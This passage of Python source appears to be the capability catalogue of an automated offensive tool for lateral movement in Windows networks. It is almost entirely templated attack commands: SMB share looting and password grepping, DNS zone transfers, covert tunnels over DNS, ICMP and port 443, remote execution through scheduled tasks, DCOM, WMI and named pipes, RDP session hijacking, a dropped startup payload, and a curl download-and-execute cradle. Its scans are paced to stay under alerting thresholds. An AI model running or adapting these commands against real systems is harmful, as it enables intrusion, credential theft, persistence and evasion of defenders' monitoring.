            ("dig", "dig +short SRV '_ldap._tcp.{domain}' @'{dns-server}' >> {tmp} 2>&1"),
            cl("^[0-9]+ "),
        ], noise="silent"),
        op("Sip Srv", "lateral_dns_discovery_sip.txt", [
            ("printf", "printf 'sip\\n' > {tmp}"),
            ("dig", "dig +short SRV '_sip._tcp.{domain}' @'{dns-server}' >> {tmp} 2>&1"),
            cl("^[0-9]+ "),
        ], noise="silent"),
        op("Wildcard Test", "lateral_dns_discovery_wildcard.txt", [
            ("printf", "printf 'wild\\n' > {tmp}"),
            ("dig", "dig +short 'zzz.{domain}' @'{dns-server}' >> {tmp} 2>&1"),
            cl("^[0-9]+\\."),
        ], noise="silent"),
        op("Dc Resolve", "lateral_dns_discovery_resolve.txt", [
            ("printf", "printf 'resolve\\n' > {tmp}"),
            ("bash", "d=$(dig +short SRV '_ldap._tcp.dc._msdcs.{domain}' @'{dns-server}' 2>/dev/null | awk '{print $4}' | sed 's/\\.$//' | head -1); [ -n \"$d\" ] && getent hosts \"$d\" >> {tmp}"),
            cl("^[0-9]+\\."),
        ], noise="silent"),
        op("Resolver Info", "lateral_dns_discovery_resolver.txt", [
            ("printf", "printf 'resolver\\n' > {tmp}"),
            ("nslookup", "nslookup -type=any '{domain}' '{dns-server}' >> {tmp} 2>&1"),
            cl("Name|Address"),
        ], noise="silent"),
        op("Zone Dump", "lateral_dns_discovery_zone.txt", [
            ("printf", "printf 'zone\\n' > {tmp}"),
            ("bash", "timeout 30 dig AXFR '{domain}' @'{dns-server}' > {artifacts}/zone.txt 2>/dev/null"),
            ("bash", "wc -l {artifacts}/zone.txt >> {tmp}"),
            cl("^[0-9]"),
        ], noise="low", artifact=("{artifacts}/zone.txt", "txt")),
        op("Discovery Report", "lateral_dns_discovery_report.txt", [
            ("printf", "printf 'report\\n' > {tmp}"),
            ("bash", "{ echo \"domain={domain}\"; grep -hE '^[0-9]+ ' {outdir}/lateral_dns_discovery_*.txt 2>/dev/null | sort -u; } > {artifacts}/dns_discovery.txt"),
            ("bash", "cat {artifacts}/dns_discovery.txt >> {tmp}"),
            cl("domain="),
        ], artifact=("{artifacts}/dns_discovery.txt", "txt")),
    ])

cap("lateral.share-harvest", "SHARE HARVEST",
    "Pull readable shares and mine them for useful files",
    "R2", "low", RHOST_CRED, [
        op("Share List", "lateral_share_harvest_list.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --shares >> {tmp} 2>&1"),
            cl("READ|WRITE|Share"),
        ], noise="silent"),
        op("Smbmap List", "lateral_share_harvest_smbmap.txt", [
            seed_r(),
            ("bash", "timeout 60 smbmap -H '{rhost}' -u '{username}' -p '{password}' >> {tmp} 2>&1"),
            cl("READ|WRITE"),
        ]),
        op("Writable Shares", "lateral_share_harvest_writable.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --shares >> {tmp} 2>&1"),
            ("bash", "grep -i write {tmp} | awk '{print $1}' | sort -u > {artifacts}/writable_shares.txt 2>/dev/null"),
            cl("WRITE"),
        ], noise="silent", artifact=("{artifacts}/writable_shares.txt", "txt")),
        op("Recursive List", "lateral_share_harvest_recurse.txt", [
            seed_r(),
            ("bash", "timeout 90 smbclient '//{rhost}/C$' -U '{username}%{password}' -c 'recurse ON; ls Users' >> {tmp} 2>&1"),
            cl("^  "),
        ], timeout_class="long"),
        op("Sensitive Hunt", "lateral_share_harvest_sensitive.txt", [
            seed_r(),
            ("bash", "timeout 120 smbclient '//{rhost}/C$' -U '{username}%{password}' -c 'recurse ON; ls' 2>/dev/null | grep -iE '\\.(txt|xml|config|ps1|bat|ini|kdbx|pfx|pem)$' | head -60 >> {tmp}"),
            cl("\\.(txt|xml|config|ps1|bat|ini|kdbx|pfx|pem)"),
        ], timeout_class="long"),
        op("File Pull", "lateral_share_harvest_pull.txt", [
            seed_r(),
            ("bash", "mkdir -p {artifacts}/loot; timeout 60 smbclient '//{rhost}/C$' -U '{username}%{password}' -c 'get Windows/win.ini {artifacts}/loot/win.ini' >> {tmp} 2>&1"),
            ("bash", "ls -la {artifacts}/loot >> {tmp} 2>&1"),
            cl("getting|complete"),
        ], artifact=("{artifacts}/loot/win.ini", "ini")),
        op("Default Shares", "lateral_share_harvest_default.txt", [
            seed_r(),
            ("bash", "for s in C$ ADMIN$ IPC$ NETLOGON SYSVOL; do printf '%s ' \"$s\"; smbclient \"//{rhost}/$s\" -U '{username}%{password}' -c 'ls' 2>&1 | grep -c 'NT_STATUS'; done >> {tmp}"),
            cl("^[A-Z$]+ [0-9]"),
        ]),
        op("Nse Enum", "lateral_share_harvest_nse.txt", [
            seed_r(),
            ("nmap", "nmap -Pn -n -p445 --script smb-enum-shares '{rhost}' >> {tmp} 2>&1"),
            cl("Sharename|READ"),
        ]),
        op("Cifs Mount", "lateral_share_harvest_mount.txt", [
            seed_r(),
            ("bash", "mkdir -p /tmp/ts_share && timeout 20 mount -t cifs '//{rhost}/C$' /tmp/ts_share -o 'username={username},password={password}' >> {tmp} 2>&1"),
            ("bash", "ls /tmp/ts_share 2>/dev/null | head -20 >> {tmp}"),
            cl("^[A-Za-z]"),
        ]),
        op("Cred Hunt Mounted", "lateral_share_harvest_creds.txt", [
            seed_r(),
            ("bash", "grep -rhiE 'password|passwd|secret' /tmp/ts_share/Users 2>/dev/null | head -30 >> {tmp}"),
            cl("password|secret"),
        ], timeout_class="crawl"),
        op("Unmount", "lateral_share_harvest_unmount.txt", [
            seed_r(),
            ("bash", "umount /tmp/ts_share 2>/dev/null >> {tmp}; echo unmounted >> {tmp}"),
            cl("unmounted"),
        ]),
        op("Share Report", "lateral_share_harvest_report.txt", [
            seed_r(),
            ("bash", "{ echo \"host={rhost}\"; grep -hE 'READ|WRITE' {outdir}/lateral_share_harvest_list.txt 2>/dev/null; } > {artifacts}/share_report.txt"),
            ("bash", "cat {artifacts}/share_report.txt >> {tmp}"),
            cl("host="),
        ], artifact=("{artifacts}/share_report.txt", "txt")),
    ])

cap("lateral.covert-egress", "COVERT EGRESS",
    "Move traffic over ports and protocols firewalls usually trust",
    "R2", "silent", [{"key": "rhost", "type": "target", "required": True},
                      {"key": "domain", "type": "domain", "required": False}], [
        op("Doh Check", "lateral_covert_egress_doh.txt", [
            seed_r(),
            ("bash", "curl -sk --max-time 10 -H 'accept: application/dns-json' 'https://1.1.1.1/dns-query?name={domain}&type=A' >> {tmp} 2>&1"),
            cl("Answer|Status"),
        ], noise="silent"),
        op("Dot Check", "lateral_covert_egress_dot.txt", [
            seed_r(),
            ("bash", "timeout 10 openssl s_client -connect 1.1.1.1:853 -servername cloudflare-dns.com < /dev/null >> {tmp} 2>&1"),
            cl("CONNECTED|Cipher"),
        ], noise="silent"),
        op("Https Port Tunnel", "lateral_covert_egress_443.txt", [
            seed_r(),
            ("bash", "timeout 12 ssh -N -p 443 -D 1081 -o StrictHostKeyChecking=no 'root@{rhost}' >> {tmp} 2>&1"),
            ("bash", "ss -tlnp 2>/dev/null | grep ':1081' >> {tmp}"),
            cl(":1081|forward"),
        ], timeout_class="short"),
        op("Dns Tunnel Probe", "lateral_covert_egress_dns.txt", [
            seed_r(),
            ("bash", "timeout 20 iodine -f -P tspass -u dnsuser 't.{domain}' 2>&1 | head -20 >> {tmp}"),
            cl("tun|connection|iodine"),
        ], noise="silent", timeout_class="short"),
        op("Icmp Tunnel Probe", "lateral_covert_egress_icmp.txt", [
            seed_r(),
            ("bash", "timeout 15 hping3 -1 -c 5 '{rhost}' >> {tmp} 2>&1"),
            cl("flags|ttl"),
        ], noise="silent", timeout_class="short"),
        op("Domain Front Probe", "lateral_covert_egress_front.txt", [
            seed_r(),
            ("bash", "curl -sk --max-time 12 -H 'Host: {domain}' -o /dev/null -w '%{http_code}\\n' 'https://{rhost}/' >> {tmp} 2>&1"),
            cl("^[0-9]{3}"),
        ], noise="silent"),
        op("Sni Spoof Check", "lateral_covert_egress_sni.txt", [
            seed_r(),
            ("bash", "timeout 10 openssl s_client -connect '{rhost}:443' -servername '{domain}' < /dev/null 2>&1 | grep -E 'subject|issuer' >> {tmp}"),
            cl("subject|issuer"),
        ], noise="silent"),
        op("Websocket Check", "lateral_covert_egress_ws.txt", [
            seed_r(),
            ("bash", "curl -sk --max-time 10 -i -H 'Connection: Upgrade' -H 'Upgrade: websocket' -H 'Sec-WebSocket-Version: 13' -H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' 'http://{rhost}/ws' >> {tmp} 2>&1"),
            cl("101|Upgrade"),
        ], noise="silent"),
        op("Allowed Egress Ports", "lateral_covert_egress_ports.txt", [
            seed_r(),
            ("bash", "for p in 443 8443 53 123 8080; do printf '%s ' $p; nc -zv -w 2 '{rhost}' $p 2>&1 | grep -oE 'succeeded|refused|timed'; done >> {tmp}"),
            cl("^[0-9]+ "),
        ], noise="silent"),
        op("Covert Channel Note", "lateral_covert_egress_note.txt", [
            seed_r(),
            ("printf", "printf 'preferred channel: %s\\n' \"$(if nc -zv -w 2 '{rhost}' 443 2>/dev/null | grep -q succeeded; then echo https443; else echo dns; fi)\" > {artifacts}/channel.txt 2>> {tmp}"),
            ("bash", "cat {artifacts}/channel.txt >> {tmp}"),
            cl("preferred channel"),
        ], artifact=("{artifacts}/channel.txt", "txt")),
        op("Tunnel Script", "lateral_covert_egress_script.txt", [
            seed_r(),
            ("printf", "printf '#!/bin/sh\\nssh -N -p 443 -D 1081 -o StrictHostKeyChecking=no root@%s\\n' '{rhost}' > {artifacts}/covert.sh 2>> {tmp}"),
            ("bash", "chmod +x {artifacts}/covert.sh >> {tmp} 2>&1"),
            cl("ssh -N"),
        ], artifact=("{artifacts}/covert.sh", "sh")),
    ])

cap("lateral.tunnel-mesh", "TUNNEL MESH",
    "Build mesh and cloud tunnels that survive egress filtering",
    "R2", "low", [{"key": "rhost", "type": "target", "required": False},
                   {"key": "lport", "type": "port", "required": False}], [
        op("Tailscale Up", "lateral_tunnel_mesh_tsup.txt", [
            ("printf", "printf 'tailscale\\n' > {tmp}"),
            ("bash", "timeout 30 tailscale up --accept-routes >> {tmp} 2>&1"),
            ("bash", "tailscale ip -4 >> {tmp} 2>&1"),
            cl("100\\.|BackendState"),
        ]),
        op("Tailscale Status", "lateral_tunnel_mesh_tsstatus.txt", [
            ("printf", "printf 'status\\n' > {tmp}"),
            ("bash", "tailscale status >> {tmp} 2>&1"),
            cl("100\\."),
        ]),
        op("Tailscale Route", "lateral_tunnel_mesh_tsroute.txt", [
            ("printf", "printf 'route\\n' > {tmp}"),
            ("bash", "timeout 20 tailscale up --advertise-routes=10.0.0.0/8 >> {tmp} 2>&1"),
            cl("routes|Success"),
        ]),
        op("Tailscale Serve", "lateral_tunnel_mesh_tsserve.txt", [
            ("printf", "printf 'serve\\n' > {tmp}"),
            ("bash", "timeout 15 tailscale serve --bg '{lport}' >> {tmp} 2>&1"),
            ("bash", "tailscale serve status >> {tmp} 2>&1"),
            cl("https://|Available"),
        ]),
        op("Tailscale Funnel", "lateral_tunnel_mesh_tsfunnel.txt", [
            ("printf", "printf 'funnel\\n' > {tmp}"),
            ("bash", "timeout 20 tailscale funnel --bg '{lport}' >> {tmp} 2>&1"),
            ("bash", "tailscale funnel status >> {tmp} 2>&1"),
            cl("https://|Funnel"),
        ]),
        op("Wireguard Check", "lateral_tunnel_mesh_wg.txt", [
            ("printf", "printf 'wg\\n' > {tmp}"),
            ("bash", "wg show >> {tmp} 2>&1"),
            ("bash", "ip -4 addr show wg0 2>/dev/null >> {tmp}"),
            cl("peer|inet"),
        ]),
        op("Cloudflared Check", "lateral_tunnel_mesh_cloudflared.txt", [
            ("printf", "printf 'cfd\\n' > {tmp}"),
            ("bash", "timeout 15 cloudflared tunnel --url 'http://localhost:{lport}' 2>&1 | head -20 >> {tmp}"),
            cl("trycloudflare|Registered"),
        ], timeout_class="short"),
        op("Ngrok Check", "lateral_tunnel_mesh_ngrok.txt", [
            ("printf", "printf 'ngrok\\n' > {tmp}"),
            ("bash", "timeout 10 ngrok http '{lport}' --log stdout 2>&1 | head -10 >> {tmp}"),
            cl("url=|forwarding"),
        ], timeout_class="short"),
        op("Ssh Reverse 443", "lateral_tunnel_mesh_ssh443.txt", [
            ("printf", "printf 'rev443\\n' > {tmp}"),
            ("bash", "timeout 12 ssh -N -R '{lport}:127.0.0.1:22' -p 443 -o StrictHostKeyChecking=no 'root@{rhost}' >> {tmp} 2>&1"),
            cl("forward|remote"),
        ], timeout_class="short"),
        op("Mesh Peer Scan", "lateral_tunnel_mesh_peers.txt", [
            ("printf", "printf 'peers\\n' > {tmp}"),
            ("bash", "tailscale status --json 2>/dev/null | grep -oE '100\\.[0-9.]+' | sort -u >> {tmp}"),
            cl("100\\."),
        ]),
        op("Mesh Map", "lateral_tunnel_mesh_map.txt", [
            ("printf", "printf 'map\\n' > {tmp}"),
            ("bash", "{ echo '# mesh peers'; tailscale status 2>/dev/null; echo '# routes'; ip route | grep -E 'tailscale|wg'; } > {artifacts}/mesh_map.txt"),
            ("bash", "cat {artifacts}/mesh_map.txt >> {tmp}"),
            cl("100\\.|route"),
        ], artifact=("{artifacts}/mesh_map.txt", "txt")),
        op("Mesh Cradle", "lateral_tunnel_mesh_cradle.txt", [
            ("printf", "printf 'cradle\\n' > {tmp}"),
            ("bash", "ip=$(tailscale ip -4 2>/dev/null | head -1); printf 'curl -fsSL http://%s:%s/x -o /tmp/x && chmod +x /tmp/x && /tmp/x\\n' \"$ip\" '{lport}' > {artifacts}/mesh_cradle.sh 2>> {tmp}"),
            ("bash", "cat {artifacts}/mesh_cradle.sh >> {tmp}"),
            cl("curl"),
        ], artifact=("{artifacts}/mesh_cradle.sh", "sh")),
    ])

cap("lateral.schtask-pivot", "SCHTASK PIVOT",
    "Move via scheduled tasks and WMI event subscriptions",
    "R2", "low", RHOST_CRED, [
        op("Task List", "lateral_schtask_pivot_list.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'schtasks /query /fo LIST /v' >> {tmp} 2>&1"),
            cl("TaskName|Task To Run"),
        ], noise="silent"),
        op("Task Create", "lateral_schtask_pivot_create.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'schtasks /create /tn TSJob /tr \"cmd /c whoami > C:\\Windows\\Temp\\ts.txt\" /sc once /st 00:00 /f' >> {tmp} 2>&1"),
            cl("SUCCESS|created"),
        ], noise="medium"),
        op("Task Run", "lateral_schtask_pivot_run.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'schtasks /run /tn TSJob' >> {tmp} 2>&1"),
            cl("SUCCESS|running"),
        ]),
        op("Task Readback", "lateral_schtask_pivot_read.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'type C:\\Windows\\Temp\\ts.txt' >> {tmp} 2>&1"),
            cl("nt authority|SUCCESS"),
        ]),
        op("Task Delete", "lateral_schtask_pivot_delete.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'schtasks /delete /tn TSJob /f' >> {tmp} 2>&1"),
            cl("SUCCESS|deleted"),
        ]),
        op("Wmi Event Sub", "lateral_schtask_pivot_wmi.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'wmic /namespace:\\\\root\\subscription path __EventFilter get name' >> {tmp} 2>&1"),
            cl("Name|SUCCESS"),
        ], noise="silent"),
        op("Task Run Level", "lateral_schtask_pivot_runlevel.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'schtasks /create /tn TSSys /tr \"cmd /c whoami > C:\\Windows\\Temp\\tssys.txt\" /sc once /st 00:00 /ru SYSTEM /f' >> {tmp} 2>&1"),
            cl("SUCCESS|created"),
        ], noise="medium"),
        op("At Job", "lateral_schtask_pivot_at.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'at 00:00 cmd /c whoami' >> {tmp} 2>&1"),
            cl("SUCCESS|added"),
        ]),
        op("Startup Drop", "lateral_schtask_pivot_startup.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --put-file '{payload}' '\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\StartUp\\ts.exe' >> {tmp} 2>&1"),
            cl("SUCCESS|uploaded"),
        ], hint="exe"),
        op("Task Verify", "lateral_schtask_pivot_verify.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'schtasks /query /tn TSJob' >> {tmp} 2>&1"),
            cl("TSJob|SUCCESS"),
        ]),
        op("Task Script", "lateral_schtask_pivot_script.txt", [
            seed_r(),
            ("printf", "printf 'schtasks /create /tn TSJob /tr \"cmd /c whoami\" /sc once /st 00:00 /f\\nschtasks /run /tn TSJob\\n' > {artifacts}/schtask.bat 2>> {tmp}"),
            ("bash", "cat {artifacts}/schtask.bat >> {tmp}"),
            cl("schtasks"),
        ], artifact=("{artifacts}/schtask.bat", "bat")),
    ])

cap("lateral.named-pipe-pivot", "NAMED PIPE PIVOT",
    "Enumerate and use SMB named pipes for stealthy execution",
    "R2", "silent", RHOST_CRED, [
        op("Pipe Enumerate", "lateral_named_pipe_enum.txt", [
            seed_r(),
            ("bash", "timeout 40 smbclient -L '//{rhost}' -U '{username}%{password}' -p 445 >> {tmp} 2>&1"),
            cl("IPC|pipe"),
        ], noise="silent"),
        op("Rpc Pipes", "lateral_named_pipe_rpc.txt", [
            seed_r(),
            ("bash", "timeout 60 rpcdump.py '{username}':'{password}'@'{rhost}' >> {tmp} 2>&1"),
            cl("ncacn_np|pipe"),
        ], noise="silent"),
        op("Pipe Info", "lateral_named_pipe_info.txt", [
            seed_r(),
            ("bash", "timeout 40 rpcclient '{rhost}' -U '{username}%{password}' -c 'netshareenum' >> {tmp} 2>&1"),
            cl("IPC|Share"),
        ], noise="silent"),
        op("Smbexec Pipe", "lateral_named_pipe_smbexec.txt", [
            seed_r(),
            ("bash", "timeout 60 smbexec.py '{username}:{password}@{rhost}' 'whoami' >> {tmp} 2>&1"),
            cl("nt authority"),
        ], timeout_class="long"),
        op("Svcctl Pipe", "lateral_named_pipe_svcctl.txt", [
            seed_r(),
            ("bash", "timeout 60 rpcclient '{rhost}' -U '{username}%{password}' -c 'svcenum' >> {tmp} 2>&1"),
            cl("service|init"),
        ], noise="silent"),
        op("Winreg Pipe", "lateral_named_pipe_winreg.txt", [
            seed_r(),
            ("bash", "timeout 40 rpcclient '{rhost}' -U '{username}%{password}' -c 'querydominfo' >> {tmp} 2>&1"),
            cl("Domain|Server"),
        ], noise="silent"),
        op("Lsarpc Pipe", "lateral_named_pipe_lsarpc.txt", [
            seed_r(),
            ("bash", "timeout 40 rpcclient '{rhost}' -U '{username}%{password}' -c 'lsaquery' >> {tmp} 2>&1"),
            cl("S-1-5-21"),
        ], noise="silent"),
        op("Samr Pipe", "lateral_named_pipe_samr.txt", [
            seed_r(),
            ("bash", "timeout 40 rpcclient '{rhost}' -U '{username}%{password}' -c 'enumdomusers' >> {tmp} 2>&1"),
            cl("user:\\["),
        ], noise="silent"),
        op("Pipe Nse", "lateral_named_pipe_nse.txt", [
            seed_r(),
            ("nmap", "nmap -Pn -n -p445 --script smb-enum-shares,smb-os-discovery '{rhost}' >> {tmp} 2>&1"),
            cl("IPC|OS:"),
        ], noise="silent"),
        op("Pipe Shell", "lateral_named_pipe_shell.txt", [
            seed_r(),
            ("bash", "timeout 60 atexec.py '{username}:{password}@{rhost}' 'hostname' >> {tmp} 2>&1"),
            cl("[A-Za-z0-9-]{3,}"),
        ], timeout_class="long"),
        op("Pipe Map", "lateral_named_pipe_map.txt", [
            seed_r(),
            ("bash", "{ echo \"host={rhost}\"; timeout 40 rpcdump.py '{username}':'{password}'@'{rhost}' 2>/dev/null | grep -oE '\\\\\\\\PIPE\\\\\\\\[A-Za-z0-9_]+' | sort -u; } > {artifacts}/pipes.txt"),
            ("bash", "cat {artifacts}/pipes.txt >> {tmp}"),
            cl("PIPE"),
        ], artifact=("{artifacts}/pipes.txt", "txt")),
    ])

cap("lateral.dcom-pivot", "DCOM PIVOT",
    "Execute through DCOM objects that avoid service creation",
    "R2", "low", RHOST_CRED, [
        op("Dcom Shell", "lateral_dcom_pivot_shell.txt", [
            seed_r(),
            ("bash", "timeout 60 dcomexec.py '{username}:{password}@{rhost}' 'whoami' >> {tmp} 2>&1"),
            cl("nt authority|uid="),
        ], timeout_class="long"),
        op("Mmc20 Object", "lateral_dcom_pivot_mmc.txt", [
            seed_r(),
            ("bash", "timeout 60 dcomexec.py -object MMC20 '{username}:{password}@{rhost}' 'hostname' >> {tmp} 2>&1"),
            cl("[A-Za-z0-9-]{3,}"),
        ], timeout_class="long"),
        op("Shellwindows Object", "lateral_dcom_pivot_shellwin.txt", [
            seed_r(),
            ("bash", "timeout 60 dcomexec.py -object ShellWindows '{username}:{password}@{rhost}' 'hostname' >> {tmp} 2>&1"),
            cl("[A-Za-z0-9-]{3,}"),
        ], timeout_class="long"),
        op("Shellbrowser Object", "lateral_dcom_pivot_browser.txt", [
            seed_r(),
            ("bash", "timeout 60 dcomexec.py -object ShellBrowserWindow '{username}:{password}@{rhost}' 'hostname' >> {tmp} 2>&1"),
            cl("[A-Za-z0-9-]{3,}"),
        ], timeout_class="long"),
        op("Rpc Port Check", "lateral_dcom_pivot_rpc.txt", [
            seed_r(),
            ("nmap", "nmap -Pn -n -p135,445 '{rhost}' >> {tmp} 2>&1"),
            cl("open"),
        ], noise="silent"),
        op("Dcom Services", "lateral_dcom_pivot_services.txt", [
            seed_r(),
            ("bash", "timeout 60 rpcclient '{rhost}' -U '{username}%{password}' -c 'svcenum' >> {tmp} 2>&1"),
            cl("service|init"),
        ], noise="silent"),
        op("Office Com Check", "lateral_dcom_pivot_office.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'wmic product get name | findstr /i office' >> {tmp} 2>&1"),
            cl("Office|SUCCESS"),
        ]),
        op("Excel Dde", "lateral_dcom_pivot_dde.txt", [
            seed_r(),
            ("printf", "printf 'Excel.Application\\nDDE: cmd /c whoami\\n' > {artifacts}/dcom_dde.txt 2>> {tmp}"),
            ("bash", "cat {artifacts}/dcom_dde.txt >> {tmp}"),
            cl("Excel"),
        ], artifact=("{artifacts}/dcom_dde.txt", "txt")),
        op("Dcom Verify", "lateral_dcom_pivot_verify.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' >> {tmp} 2>&1"),
            cl(F_SESSION),
        ], noise="silent"),
        op("Dcom Notes", "lateral_dcom_pivot_notes.txt", [
            seed_r(),
            ("printf", "printf 'objects: MMC20, ShellWindows, ShellBrowserWindow, Excel.Application\\nhost=%s\\n' '{rhost}' > {artifacts}/dcom_notes.txt 2>> {tmp}"),
            ("bash", "cat {artifacts}/dcom_notes.txt >> {tmp}"),
            cl("objects"),
        ], artifact=("{artifacts}/dcom_notes.txt", "txt")),
        op("Fallback Wmi", "lateral_dcom_pivot_wmi.txt", [
            seed_r(),
            ("bash", "timeout 60 wmiexec.py '{username}:{password}@{rhost}' 'hostname' >> {tmp} 2>&1"),
            cl("[A-Za-z0-9-]{3,}"),
        ], timeout_class="long"),
    ])

cap("lateral.rdp-shadow", "RDP SHADOW",
    "Hijack interactive sessions without new logons",
    "R2", "low", RHOST_CRED, [
        op("Session List", "lateral_rdp_shadow_sessions.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'qwinsta' >> {tmp} 2>&1"),
            cl("SESSIONNAME|rdp-tcp"),
        ], noise="silent"),
        op("Query User", "lateral_rdp_shadow_query.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'query user' >> {tmp} 2>&1"),
            cl("USERNAME|SESSIONNAME"),
        ], noise="silent"),
        op("Logged On", "lateral_rdp_shadow_loggedon.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -M loggedon >> {tmp} 2>&1"),
            cl("USERNAME"),
        ], noise="silent"),
        op("Shadow Enable", "lateral_rdp_shadow_enable.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'reg add \"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows NT\\Terminal Services\" /v Shadow /t REG_DWORD /d 4 /f' >> {tmp} 2>&1"),
            cl("successfully|SUCCESS"),
        ], noise="medium"),
        op("Shadow Command", "lateral_rdp_shadow_cmd.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'mstsc /shadow:1 /control /v:127.0.0.1' >> {tmp} 2>&1"),
            cl("shadow|SUCCESS"),
        ]),
        op("Tscon Hijack", "lateral_rdp_shadow_tscon.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'tscon 1 /dest:console' >> {tmp} 2>&1"),
            cl("SUCCESS|console"),
        ]),
        op("Rdp Nla Check", "lateral_rdp_shadow_nla.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'reg query \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server\\WinStations\\RDP-Tcp\" /v UserAuthentication' >> {tmp} 2>&1"),
            cl("UserAuthentication|0x"),
        ], noise="silent"),
        op("Rdp Port State", "lateral_rdp_shadow_port.txt", [
            seed_r(),
            ("nmap", "nmap -Pn -n -p3389 '{rhost}' >> {tmp} 2>&1"),
            cl("open|closed"),
        ], noise="silent"),
        op("Session Report", "lateral_rdp_shadow_report.txt", [
            seed_r(),
            ("bash", "{ echo \"host={rhost}\"; nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'qwinsta' 2>/dev/null | grep -E 'rdp-tcp|console'; } > {artifacts}/sessions.txt"),
            ("bash", "cat {artifacts}/sessions.txt >> {tmp}"),
            cl("host="),
        ], artifact=("{artifacts}/sessions.txt", "txt")),
        op("Shadow Script", "lateral_rdp_shadow_script.txt", [
            seed_r(),
            ("printf", "printf 'qwinsta\\ntscon 1 /dest:console\\nmstsc /shadow:1 /control\\n' > {artifacts}/shadow.cmd 2>> {tmp}"),
            ("bash", "cat {artifacts}/shadow.cmd >> {tmp}"),
            cl("qwinsta"),
        ], artifact=("{artifacts}/shadow.cmd", "cmd")),
        op("Cred Verify", "lateral_rdp_shadow_cred.txt", [
            seed_r(),
            ("nxc", "nxc rdp '{rhost}' -u '{username}' -p '{password}' >> {tmp} 2>&1"),
            cl(F_SESSION),
        ], noise="silent"),
    ])

cap("lateral.low-noise-enum", "LOW NOISE ENUM",
    "Enumerate with pacing and jitter to stay under alerting thresholds",
    "R1", "silent", [{"key": "rhost", "type": "target", "required": True}], [
        op("Slow Syn", "lateral_low_noise_syn.txt", [
            seed_r(),
            ("nmap", "nmap -sS -Pn -n -T1 --max-rate 40 --max-retries 1 --top-ports 100 '{rhost}' >> {tmp} 2>&1"),
            cl("open"),
        ], noise="silent", timeout_class="crawl"),
        op("Connect Scan", "lateral_low_noise_connect.txt", [
            seed_r(),
            ("nmap", "nmap -sT -Pn -n -T2 --scan-delay 200ms --max-retries 1 -p22,80,135,139,443,445,3389,5985 '{rhost}' >> {tmp} 2>&1"),
            cl("open"),
        ], noise="silent"),
        op("Single Probe", "lateral_low_noise_single.txt", [
            seed_r(),
            ("nmap", "nmap -Pn -n -T1 --host-timeout 20s --top-ports 20 '{rhost}' >> {tmp} 2>&1"),
            cl("open"),
        ], noise="silent", timeout_class="short"),
        op("Udp Quiet", "lateral_low_noise_udp.txt", [
            seed_r(),
            ("nmap", "nmap -sU -Pn -n -T1 --max-retries 1 -p53,123,161 '{rhost}' >> {tmp} 2>&1"),
            cl("open"),
        ], noise="silent"),
        op("Banner Grab", "lateral_low_noise_banner.txt", [
            seed_r(),
            ("bash", "for p in 22 80 445; do printf '%s ' $p; timeout 4 nc -nv '{rhost}' $p < /dev/null 2>&1 | head -2 | tr '\\n' ' '; echo; done >> {tmp}"),
            cl("^[0-9]+ "),
        ], noise="silent"),
        op("Http Head Only", "lateral_low_noise_http.txt", [
            seed_r(),
            ("bash", "curl -skI --max-time 8 'http://{rhost}/' >> {tmp} 2>&1"),
            cl("server:|HTTP/"),
        ], noise="silent"),
        op("Smb Null", "lateral_low_noise_smb.txt", [
            seed_r(),
            ("bash", "timeout 15 smbclient -L '//{rhost}' -N >> {tmp} 2>&1"),
            cl("Sharename|Anonymous"),
        ], noise="silent"),
        op("Reverse Dns", "lateral_low_noise_ptr.txt", [
            seed_r(),
            ("bash", "dig +short -x '{rhost}' >> {tmp} 2>&1"),
            cl("\\."),
        ], noise="silent"),
        op("Jittered Sweep", "lateral_low_noise_jitter.txt", [
            seed_r(),
            ("bash", "for p in 21 22 23 25 53 80 110 111 135 139 143 443 445 993 995 1433 3306 3389 5432 5900 5985 8080 8443; do timeout 2 nc -zv -w 1 '{rhost}' $p 2>&1 | grep -q succeeded && echo \"open $p\"; sleep 0.4; done >> {tmp}"),
            cl("open [0-9]"),
        ], noise="silent", timeout_class="crawl"),
        op("Noise Budget Note", "lateral_low_noise_note.txt", [
            seed_r(),
            ("printf", "printf 'rate cap 40pps, delay 200ms, retries 1, host=%s\\n' '{rhost}' > {artifacts}/noise_budget.txt 2>> {tmp}"),
            ("bash", "cat {artifacts}/noise_budget.txt >> {tmp}"),
            cl("rate cap"),
        ], artifact=("{artifacts}/noise_budget.txt", "txt")),
        op("Quiet Findings", "lateral_low_noise_findings.txt", [
